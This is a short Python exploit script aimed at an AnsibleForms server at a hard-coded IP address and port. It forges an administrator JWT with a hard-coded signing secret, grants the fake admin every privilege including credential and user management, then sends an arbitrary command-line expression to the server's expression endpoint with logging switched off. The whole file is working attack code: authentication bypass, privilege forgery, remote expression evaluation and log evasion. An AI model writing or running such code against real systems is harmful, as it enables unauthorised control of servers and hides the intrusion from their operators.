import json, urllib.request, urllib.error, sys, time, base64, hmac, hashlib
B = "http://52.64.166.37:20165"
SECRET = b"j6fz%Q9S2YJC?x|u"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def forge(user):
    hdr = {"alg": "HS256", "typ": "JWT"}
    payload = {"user": user, "access": True, "iss": "ansibleforms", "iat": int(time.time()), "exp": int(time.time()) + 3600}
    h = b64u(json.dumps(hdr, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
admin = {"id":1,"username":"administrator","type":"local","email":"admin@local","groups":[],"roles":["public","admin"],
 "options":{"showSettings":True,"showDesigner":True,"showLogs":True,"allowBackupOps":True,"allowScheduledJobs":True,"allowStoredJobs":True,"allowLogin":True,"enableLogin":True,"showJobs":True,"showRepositories":True,"allowRepositories":True,"showCredentials":True,"allowCredentials":True,"showAllJobs":True,"allowJobDelete":True,"allowJobApprove":True,"showUsers":True,"showGroups":True,"allowUsers":True,"allowGroups":True}}
tok = forge(admin)
def call(method, path, data=None, raw=False):
    r = urllib.request.Request(B + path, data=json.dumps(data).encode() if data is not None else None,
        headers={"Content-Type":"application/json","Authorization":f"Bearer {tok}"}, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            b = resp.read().decode()
            return resp.status, (b if raw else b[:2000])
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()[:800]
    except Exception as e:
        return -1, str(e)[:200]
if __name__ == "__main__":
    expr = sys.argv[1]
    st, body = call("POST", "/api/v2/expression?noLog=true", {"expression": expr})
    print(st, body)
